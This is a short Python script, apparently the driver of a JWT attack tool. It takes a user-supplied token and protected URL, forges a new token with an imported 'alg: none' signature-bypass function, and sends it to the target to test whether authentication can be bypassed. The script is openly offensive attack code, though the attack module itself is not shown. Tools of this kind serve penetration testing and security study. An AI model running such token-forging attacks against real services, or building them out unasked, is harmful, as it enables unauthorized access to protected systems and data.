from banner import show_banner

show_banner()

from jwt_parser import parse_jwt
from attacks.none_alg import none_alg_attack
from sender import send_request

token = input("JWT Token: ")
url = input("Protected URL: ")

header, payload, sig = parse_jwt(token)
new_token = none_alg_attack(header, payload)

status, body = send_request(url, new_token)
print("Status:", status)
